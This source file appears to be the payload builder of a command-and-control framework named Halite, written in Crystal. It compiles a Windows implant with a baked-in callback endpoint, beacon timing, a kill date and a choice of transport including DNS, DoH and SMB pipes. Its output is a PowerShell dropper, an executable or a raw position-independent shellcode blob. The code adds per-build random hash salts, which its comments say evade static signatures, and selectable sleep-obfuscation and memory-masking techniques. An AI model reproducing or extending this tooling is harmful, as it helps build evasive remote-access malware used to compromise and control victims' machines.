require "file_utils"
require "./models"
require "./profile"

module Halite
  # Compiles the implant tree into a standalone payload. Builds are serialized
  # (one at a time) and run on their own fiber: the requesting route returns
  # immediately and the outcome is broadcast on the event hub as
  # payload_ready / payload_failed. A build carries no agent identity — the
  # binary only bakes the listener endpoint and its own payload id; the agent
  # record is created when the implant first checks in with that id.
  class Builder
    BUILD_TIMEOUT  = 2.minutes
    LOG_TAIL_BYTES = 8192

    def initialize(@config : Config)
      @mutex = Mutex.new
    end

    # Per-payload working directory and artifact path under the build dir.
    def self.payload_dir(id : Int64) : String
      File.join(Halite.config.build_dir, "payload-#{id}")
    end

    def self.payload_file(id : Int64, artifact : String) : String
      name = case artifact
             when "bin" then "geode.bin"
             else "geode.exe"
             end
      File.join(payload_dir(id), name)
    end

    # Removes a finished/failed build's files (best effort).
    def remove_files(id : Int64) : Nil
      dir = self.class.payload_dir(id)
      FileUtils.rm_rf(dir) if File.directory?(dir)
    end

    # Kicks off an async build for *payload*.
    def start(payload : Payload) : Nil
      spawn do
        @mutex.synchronize { run_build(payload) }
      end
    end

    private def run_build(payload : Payload) : Nil
      status = "failed"
      size = Int64.new(0)
      log = ""
      begin
        result = compile(payload)
        status = result[:status]
        size = result[:size]
        log = result[:log]
      rescue ex
        log = "builder error: #{ex.message}"
      end

      updated = Halite.store.update_payload(payload.id, status, size, tail(log, LOG_TAIL_BYTES))
      Halite.hub.broadcast do |b|
        b.object do
          b.field "type", status == "ready" ? "payload_ready" : "payload_failed"
          if updated
            b.field "payload" { updated.to_json(b) }
          else
            # Row vanished mid-build (e.g. the agent was deleted).
            b.field "payload_id", payload.id
          end
        end
      end
    end

    # Runs `make` against the implant tree with the payload config baked in
    # via -D defines, then wraps the binary for ps1 payloads (base64-embedded
    # in a PowerShell dropper script). The bin artifact instead drives the
    # Makefile's `pic` target: a -nostdlib PIC link binified into a raw
    # manual-map blob (no wrapper - the .bin *is* the artifact). Returns
    # {status, size, log}.
    private def compile(payload : Payload) : {status: String, size: Int64, log: String}
      dir = self.class.payload_dir(payload.id)
      bin = payload.artifact == "bin"
      out_path = File.join(dir, bin ? "geode.bin" : "geode.exe")
      # Wipe the build dir first: the -D defines ride on the command line, so
      # make's timestamp-based up-to-date check would otherwise reuse stale
      # objects (and a stale binary) whenever a payload id is recycled or a
      # listener's endpoint/transport changed since the last build. (The pic
      # objects live under BUILD/pic, inside the same wipe.)
      FileUtils.rm_rf(dir)
      FileUtils.mkdir_p(dir)

      # Malleable profile header (docs/protocol.md "Malleable profiles"): the
      # generated gen/pic_profile.h the implant's profile.c/http.c consume. A
      # NULL payload profile emits the all-defaults header (one code path — the
      # defaults ARE today's wire). The dir wipe above guarantees a fresh copy.
      gen_dir = File.join(dir, "gen")
      FileUtils.mkdir_p(gen_dir)
      profile = payload.profile || Profile.default
      File.write(File.join(gen_dir, "pic_profile.h"), profile.to_c_header)

      args = ["-C", @config.implant_dir]
      args << "pic" if bin
      # Per-build hash/string salt: the Makefile feeds it to tools/mkhash,
      # which derives the ROR13-64 seed and the XOR key for this build's
      # generated pic_hash.h (fresh random constants per blob - a static
      # signature over the hash surface misses on the next build). The dir
      # wipe above guarantees the header regenerates. 8 random bytes = 16
      # hex digits, exactly a uint64 (more digits would saturate strtoull).
      salt = "0x#{Random::Secure.hex(8)}"
      args += [
        "CC=#{compiler_for(payload.arch)}",
        "BUILD=#{dir}",
        bin ? "PIC_OUT=#{out_path}" : "OUT=#{out_path}",
        "EXTRA_CPPFLAGS=#{defines_for(payload)}",
        "HALITE_HASH_SALT=#{salt}",
      ]

      proc =
        begin
          # Run make in its OWN session where setsid(1) is available
          # (Linux): the timeout kill below then signals the whole
          # process group, so compiler children that outlive `make` die
          # with it instead of holding the output pipes open as orphans.
          # Without setsid (or if it vanishes mid-run), fall back to the
          # single-process kill.
          Process.new("setsid", ["make"] + args,
            output: Process::Redirect::Pipe, error: Process::Redirect::Pipe)
        rescue File::NotFoundError
          Process.new("make", args,
            output: Process::Redirect::Pipe, error: Process::Redirect::Pipe)
        end
      stdout_io = IO::Memory.new
      stderr_io = IO::Memory.new
      # The copy fibers signal completion so the log is assembled AFTER
      # they finish: the pipes close only when the process (and any group
      # member still holding a write end) exits, and assembling earlier
      # missed trailing compiler output.
      copied = Channel(Nil).new(2)
      spawn do
        begin
          IO.copy(proc.output.not_nil!, stdout_io)
        rescue
        end
        copied.send(nil)
      end
      spawn do
        begin
          IO.copy(proc.error.not_nil!, stderr_io)
        rescue
        end
        copied.send(nil)
      end

      # Run the build on a fiber and race it against the timeout; on
      # timeout kill the process (group, where available) and let the
      # bounded drain below let the copy fibers finish.
      finished = Channel(Process::Status?).new(1)
      spawn do
        begin
          finished.send(proc.wait)
        rescue
          finished.send(nil)
        end
      end

      timed_out = false
      status = nil
      select
      when result = finished.receive
        status = result
      when timeout(BUILD_TIMEOUT)
        timed_out = true
        begin
          {% if flag?(:linux) %}
            # Signal the whole process group (make + its recipe
            # children): the child is its own group leader when the
            # setsid wrapper was used; the negative-pid kill fails
            # otherwise (ESRCH), so fall back to the single process.
            if LibC.kill(-proc.pid.to_i, Signal::KILL.value) != 0
              proc.signal(Signal::KILL)
            end
          {% else %}
            proc.signal(Signal::KILL)
          {% end %}
        rescue
        end
        spawn do
          begin
            proc.wait
          rescue
          end
        end
      end

      # Bounded drain: wait for the copy fibers before assembling the
      # log, so a wedged orphan (the no-setsid fallback) cannot pin the
      # build fiber forever.
      2.times do
        select
        when copied.receive
        when timeout(5.seconds)
        end
      end

      log = String.build do |io|
        io << stdout_io.to_s
        io << stderr_io.to_s unless stderr_io.to_s.empty?
      end
      log += "\n[build timed out after #{BUILD_TIMEOUT}]\n" if timed_out

      if !timed_out && status && status.success? && File.file?(out_path)
        {status: "ready", size: File.size(out_path).to_i64, log: log}
      else
        {status: "failed", size: Int64.new(0), log: log}
      end
    end

    private def compiler_for(arch : String) : String
      return @config.cc unless @config.cc.empty?
      arch == "x86" ? "i686-w64-mingw32-gcc" : "x86_64-w64-mingw32-gcc"
    end

    # -D flags that bake the payload config into main.c — endpoint, beacon
    # timing, the payload's own id (the implant checks in with it and the
    # server answers with a fresh agent identity) and, when set, the kill
    # date as a UTC-midnight epoch. No environment variables are involved;
    # everything rides the make command line. String values are wrapped in
    # single quotes so the recipe shell hands the double quotes through to
    # the compiler (C string literals); hosts are validated charset-wise by
    # the listener route before they get here. Public so the specs can pin
    # the baked defines (the stub-tree builds never see them).
    def defines_for(payload : Payload) : String
      if payload.transport == "smb" && payload.profile
        raise ArgumentError.new("smb payloads do not support profiles or crypt")
      end
      String.build do |io|
        io << "-DHALITE_HOST='\"" << payload.host << "\"'"
        io << " -DHALITE_PORT=" << payload.port.to_s
        io << " -DHALITE_PAYLOAD_ID=" << payload.id.to_s
        io << " -DHALITE_SLEEP=" << payload.sleep.to_s
        io << " -DHALITE_JITTER=" << payload.jitter.to_s
        if (date = payload.kill_date) && (epoch = Halite.parse_kill_date(date))
          # Kill date: the implant exits cleanly once the UTC wall clock
          # reaches this epoch (no farewell check-in). The route validated
          # the stored date; parse_kill_date is total for it (nil = blank).
          io << " -DHALITE_KILL_EPOCH=" << epoch.to_s
        end
        unless payload.transport == "http"
          # Non-default transports (tcp: raw Halite frames on a bare socket,
          # dns: TXT queries to a nameserver, doh: the same exchange over
          # RFC 8484 HTTP) are baked in explicitly.
          io << " -DHALITE_TRANSPORT='\"" << payload.transport << "\"'"
        end
        if payload.transport == "http" && payload.tls
          # HTTPS listener snapshot (docs/protocol.md "HTTPS listeners"):
          # the listener carried a certificate at build time, so the
          # implant's http transport upgrades to TLS (WinHTTP). The
          # cert/key paths stay server-side; only the flag is baked in.
          io << " -DHALITE_HTTPS"
        end
        unless payload.sleep_tech == "win32"
          # Sleep obfuscation (implant/src/sleep.h): non-default wait
          # primitive (nt/sys/ekko/zilean/foliage) baked in explicitly.
          io << " -DHALITE_SLEEP_TECH='\"" << payload.sleep_tech << "\"'"
        end
        unless payload.sleep_mask == "none"
          # In-memory mask axis (xor/rc4) around the sleep window; the ROP
          # techniques carry their own in-chain RC4 when this is non-none.
          io << " -DHALITE_SLEEP_MASK='\"" << payload.sleep_mask << "\"'"
        end
        if payload.transport == "dns" || payload.transport == "doh"
          # DNS-family payloads encode their queries under the zone domain:
          # it rides along as a define (doh additionally gets the
          # advertised callback URL below; the TLS cert/key paths stay
          # server-side and are never baked in).
          io << " -DHALITE_DNS_DOMAIN='\"" << payload.dns_domain.not_nil! << "\"'"
        end
        if payload.transport == "doh"
          # DoH payloads POST each chunked query to the listener's
          # advertised URL (resolved at listener creation, so the snapshot
          # is always the complete URL).
          io << " -DHALITE_DOH_URL='\"" << payload.doh_url.not_nil! << "\"'"
        end
        if payload.transport == "smb"
          pipe = payload.pipe_path ||
            raise ArgumentError.new("smb payload is missing its pipe_path")
          # Backslashes must survive both the make recipe shell and the C
          # compiler. Quote the complete C literal for the shell, and escape
          # quotes/backslashes/control bytes for C; single quotes in a pipe
          # name use the standard shell '"'"' escape.
          io << " -DHALITE_PIPE_PATH=" << shell_quote(c_string_literal(pipe))
        end
        if payload.debug
          # Debug builds light up the implant's stderr logging (util.h).
          io << " -DHALITE_DEBUG"
        end
      end
    end

    # C string literal used by the SMB define. Work on UTF-8 bytes so an
    # octal escape always denotes exactly one byte, including for non-ASCII
    # pipe names.
    private def c_string_literal(value : String) : String
      String.build do |io|
        io.write_byte 0x22_u8
        value.to_slice.each do |byte|
          case byte
          when 0x22_u8 then io << "\\\""
          when 0x5c_u8 then io << "\\\\"
          else
            if byte < 0x20_u8 || byte > 0x7e_u8
              io << sprintf("\\%03o", byte)
            else
              io.write_byte byte
            end
          end
        end
        io.write_byte 0x22_u8
      end
    end

    # Single-quote one shell word. The C literal's double quotes must reach
    # the compiler, while shell metacharacters and single quotes in a valid
    # pipe name must never become recipe syntax.
    private def shell_quote(value : String) : String
      String.build do |io|
        io.write_byte 0x27_u8
        value.each_char do |c|
          if c.ord == 0x27
            io << "'\"'\"'"
          elsif c.ord == 0x24
            # make expands dollars again when the recipe is rendered; $$ is
            # the literal-dollar escape through that second expansion pass.
            io << "$$"
          else
            io << c
          end
        end
        io.write_byte 0x27_u8
      end
    end

    # Keeps the *end* of a possibly-huge log (compiler errors land there),
    # backing off to a UTF-8 character boundary.
    private def tail(text : String, max_bytes : Int32) : String
      return text if text.bytesize <= max_bytes
      bytes = text.to_slice
      start_index = bytes.size - max_bytes
      while start_index < bytes.size && (bytes[start_index] & 0xC0_u8) == 0x80_u8
        start_index += 1
      end
      String.new(bytes[start_index..])
    end
  end
end